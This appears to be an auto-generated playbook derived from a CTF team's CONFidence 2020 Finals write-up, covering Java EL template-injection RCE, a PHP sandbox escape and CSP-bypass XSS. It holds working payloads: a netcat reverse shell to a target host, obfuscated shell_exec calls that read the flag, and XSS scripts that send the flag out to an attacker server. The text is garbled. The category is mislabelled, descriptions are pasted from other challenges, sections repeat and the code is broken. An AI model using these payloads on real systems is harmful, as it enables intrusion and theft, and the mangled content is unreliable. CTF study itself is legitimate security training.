# CONFidence 2020 CTF Finals

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-9EF34E7EB6C0E97F`
> Repository: balsn/ctf_writeup
> Original path: 20200905-confidence2020ctffinals/README.md
> Source: https://github.com/balsn/ctf_writeup/blob/f9d99dc0f446376cb8a4882d09d80a37c8fa79cf/20200905-confidence2020ctffinals/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: crypto

**Category:** `crypto`
**Subcategory:** `general`
**Platform:** 20200905 Confidence 2020 Ctffinals
**Difficulty:** 

## Description

This is a XSS challenge and flag is in /flag (JSONP script endpoint). However, strict CSP is deployed: So we cannot just fecth("/flag") and read the content. We have to somehow inject with valid nonce. On one of the page, we have an XSS endpoint. The payload is inside block so we don't have to worry about nonce. We just retrieve the nonce through document.querySelector("script").nonce; and use document.write to load the flag. The attack steps: 1. Redirect admin to our page using <meta http-equiv="refresh" content=... 2. Redirect admin to the DOM XSS page note/UUID?theme=XSS_PAYLOAD 3. Retrieve the nonce and load the flag 4. Javascript redirection location= the exfiltrate the flag Flag: <REDACTED_FLAG> This is apparently an unintended solution. Another unintended solution is using window.open. See @terjanq's payload for details. Both solution does not exploit through the flag

## Concept

This is a XSS challenge and flag is in /flag (JSONP script endpoint). However, strict CSP is deployed: So we cannot just fecth("/flag") and read the content. We have to somehow inject with valid nonce. On one of the page, we have an XSS endpoint. The payload is inside block so we don't have to worry about nonce. We just retrieve the nonce through document.querySelector("script").nonce; and use document.write to load the flag. The attack steps: 1. Redirect admin to our page using <meta http-equiv="refresh" content=... 2. Redirect admin to the DOM XSS page note/UUID?theme=XSS_PAYLOAD 3. Retrieve the nonce and load the flag 4. Javascript redirection location= the exfiltrate the flag Flag: <REDACTED_FLAG> This is apparently an unintended solution. Another unintended solution is using window.open. See @terjanq's payload for details. Both solution does not exploit through the flag

## Objective

Reproduce the documented solution for CONFidence 2020 CTF Finals and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Password Manager
- Password Manager (command 2)
- HAHA Jail
- HAHA Jail (command 2)

## Tools

netcat, python, sage

## Phases

### analysis: Password Manager

This blackbox challenge has only one input box. After some fuzzing @how2hack found the input ${7*7} will return 49. Based on JSESSIONID, we know this is a Java application. After some trial and error, we google the error message and find it's Java Unified Expression Language. This articile demos how to RCE through this template injection. Here is the final RCE payload:

Documented artifact:
> ${context}

de.odysseus.el.util.SimpleContext@5bd317d3

**Expected:** return 49.

### analysis: Password Manager (command 2)

This blackbox challenge has only one input box. After some fuzzing @how2hack found the input ${7*7} will return 49. Based on JSESSIONID, we know this is a Java application. After some trial and error, we google the error message and find it's Java Unified Expression Language. This articile demos how to RCE through this template injection. Here is the final RCE payload:

Documented artifact:
${true.getClass().forName("java.lang.Runtime").getMethods()[6].invoke(true.getClass().forName("java.lang.Runtime")).exec("busybox nc {target_ip} 1337 -e sh")}";

# <REDACTED_FLAG>

**Expected:** return 49.

### analysis: HAHA Jail

The server uses hhvm to run the php sandbox. Here is a simple hello world sample: The server also has a lots of keyword filter. For instance, the source code cannot contain shell_exec. However this is trivial to bypass as PHP is a pretty dynamic language. Flag: <REDACTED_FLAG>

Documented artifact:
>
function main(): void {
echo 123;
}

### analysis: HAHA Jail (command 2)

The server uses hhvm to run the php sandbox. Here is a simple hello world sample: The server also has a lots of keyword filter. For instance, the source code cannot contain shell_exec. However this is trivial to bypass as PHP is a pretty dynamic language. Flag: <REDACTED_FLAG>

Documented artifact:
>                                                                                                                         
function main(): void {
  echo call_user_func("shell_\x65xec","cat \x2fvar\x2fwww\x2f*lag* 1>&2");
}

### analysis: Yet Another Cat Challenge

This is a XSS challenge and flag is in /flag (JSONP script endpoint). However, strict CSP is deployed: So we cannot just fecth("/flag") and read the content. We have to somehow inject with valid nonce. On one of the page, we have an XSS endpoint. The payload is inside block so we don't have to worry about nonce. We just retrieve the nonce through document.querySelector("script").nonce; and use document.write to load the flag. The attack steps: 1. Redirect admin to our page using <meta http-equiv

```python
#!/usr/bin/env python3
import requests
from base64 import b64encode
from urllib.parse import quote
def replace(x):
    for old, new in [
        ('"', '\\x22'),
        ('', '\\x3e'),
        ('\n', ''),
        ]:
        x = x.replace(old, new)
    return x
payload = quote(replace('''
nonce=document.querySelector(`script`).nonce;
document.write(`
location="//{target_ip}:1337/flag.html?"+btoa(flag)`);
'''))
redirect_url = 'http://yacc.zajebistyc.tf/note/b02e8d7d-be2a-455d-8eeb-2d0db6194a95?theme=' + payload
print(redirect_url)

# cat type payload
print(f''.replace('"', '&quot;'))
# index.html
f'''
location = '{redirect_url}'
'''
```

**Expected:** default-src 'none'; form-action 'self'; frame-ancestors 'none'; style-src https://stackpath.bootstrapcdn.com/bootstrap/4.5.2/css/bootstrap.min.css; img-src 'self'; script-src 'nonce-GXj7n92IV_gjalKGExKGCg' https://www.google.com/recaptcha/ https://www.gstatic.com/recaptcha/; frame-src https://www.google.com/recaptcha/

### analysis: Yet Another Cat Challenge (command 2)

This is a XSS challenge and flag is in /flag (JSONP script endpoint). However, strict CSP is deployed: So we cannot just fecth("/flag") and read the content. We have to somehow inject with valid nonce. On one of the page, we have an XSS endpoint. The payload is inside block so we don't have to worry about nonce. We just retrieve the nonce through document.querySelector("script").nonce; and use document.write to load the flag. The attack steps: 1. Redirect admin to our page using <meta http-equiv

Documented artifact:
http://yayacc.zajebistyc.tf/flag?var=%42%4D%50%00%00%00%00%00%00%00%20%00%00%00%0C%00%00%00%08%00%0A%00%01%00%01%00%FF%FF%FF%00%00%00

**Expected:** default-src 'none'; form-action 'self'; frame-ancestors 'none'; style-src https://stackpath.bootstrapcdn.com/bootstrap/4.5.2/css/bootstrap.min.css; img-src 'self'; script-src 'nonce-GXj7n92IV_gjalKGExKGCg' https://www.google.com/recaptcha/ https://www.gstatic.com/recaptcha/; frame-src https://www.google.com/recaptcha/

### analysis: Yet Another Yet Another Cat Challenge

This is a fixed version of the previous challenge by removing the script element document.scripts[0].remove(). We can no longer retrieve the nonce. However, violating CSP will fire an event SecurityPolicyViolationEvent, which can be useful to retrieve the nonce. The attack steps are exactly the same as the previous challenge. Flag: <REDACTED_FLAG> For the intended solution, please refer to the previous challenge's write-up.

```python
#!/usr/bin/env python3
import requests
from base64 import b64encode
from urllib.parse import quote
def replace(x):
    for old, new in [
        ('"', '\\x22'),
        ('', '\\x3e'),
        ('\n', ''),
        ]:
        x = x.replace(old, new)
    return x
payload = quote(replace('''
document.addEventListener(`securitypolicyviolation`, function (e) {
  nonce=e.originalPolicy.substring(182, 204);
  document.write(`location="//{target_ip}:1337/flag222.html?"+btoa(flag)`);
});
fetch(`foo`)
'''))
redirect_url = 'http://yayacc.zajebistyc.tf/note/6fadeb7c-b5cc-426c-b7dc-92a7cba5fdd7?theme=' + payload
print(redirect_url)

# cat type payload
print(f''.replace('"', '&quot;'))
# index.html
f'''
location = '{redirect_url}'
'''
```

## Source

- Repository: `balsn/ctf_writeup`
- Path: `20200905-confidence2020ctffinals/README.md`
- Commit: `f9d99dc0f446376cb8a4882d09d80a37c8fa79cf`
- URL: https://github.com/balsn/ctf_writeup/blob/f9d99dc0f446376cb8a4882d09d80a37c8fa79cf/20200905-confidence2020ctffinals/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
